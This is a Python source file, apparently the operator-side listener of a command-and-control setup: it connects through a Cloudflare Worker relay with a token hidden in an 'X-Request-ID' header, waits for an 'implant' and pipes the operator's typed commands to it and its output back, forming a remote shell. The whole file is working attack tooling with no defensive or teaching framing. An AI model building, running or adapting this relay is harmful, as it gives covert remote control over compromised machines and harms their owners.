#!/usr/bin/env python3
"""Listener for the optional Cloudflare Worker relay.

Configuration comes from the environment (or a local, git-ignored
``relay/.env`` file):

    ERS_RELAY_URL    wss://<worker>.workers.dev/?r=l
    ERS_RELAY_TOKEN  shared token, also stored as the Worker secret RELAY_TOKEN

No credential is stored in this file.  The script never installs packages
silently; install ``websockets`` yourself.
"""

import asyncio
import os
import sys
from pathlib import Path

try:
    import websockets
except ImportError:  # pragma: no cover - dependency check
    print("error: websockets is required: python3 -m pip install websockets", file=sys.stderr)
    raise SystemExit(2)

AUTH_HEADER = "X-Request-ID"
ENV_FILE = Path(__file__).resolve().parent / ".env"


def load_env_file(path: Path) -> None:
    """Populate ERS_RELAY_* variables from a simple KEY=VALUE file."""
    if not path.is_file():
        return
    for raw in path.read_text(encoding="utf-8").splitlines():
        line = raw.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        key, _, value = line.partition("=")
        key = key.strip()
        if key.startswith("ERS_RELAY_") and key not in os.environ:
            os.environ[key] = value.strip().strip('"').strip("'")


def require(name: str) -> str:
    value = os.environ.get(name, "").strip()
    if not value:
        print(
            f"error: {name} is not set. Export it or create {ENV_FILE}.",
            file=sys.stderr,
        )
        raise SystemExit(2)
    return value


async def main() -> None:
    load_env_file(ENV_FILE)
    worker_url = require("ERS_RELAY_URL")
    token = require("ERS_RELAY_TOKEN")
    headers = {AUTH_HEADER: token}

    if not worker_url.startswith(("wss://", "ws://")):
        print("error: ERS_RELAY_URL must start with wss:// or ws://", file=sys.stderr)
        raise SystemExit(2)

    safe_url = worker_url.split("?", 1)[0]
    print(f"[*] Connecting to relay: {safe_url}")

    while True:
        try:
            async with websockets.connect(worker_url, additional_headers=headers) as ws:
                print("[+] Connected to relay. Waiting for implant...")
                loop = asyncio.get_event_loop()

                async def read_stdin() -> None:
                    while True:
                        line = await loop.run_in_executor(None, sys.stdin.readline)
                        if not line:
                            break
                        await ws.send(line)

                async def write_stdout() -> None:
                    async for msg in ws:
                        if isinstance(msg, bytes):
                            msg = msg.split(b"\x00", 1)[0]
                            os.write(sys.stdout.fileno(), msg)
                        else:
                            msg = msg.split("\x00", 1)[0]
                            sys.stdout.write(msg)
                            sys.stdout.flush()

                await asyncio.gather(read_stdin(), write_stdout())
        except (websockets.ConnectionClosed, ConnectionRefusedError, OSError) as exc:
            print(f"\n[*] Disconnected ({exc}), reconnecting in 3s...")
            await asyncio.sleep(3)


if __name__ == "__main__":
    asyncio.run(main())
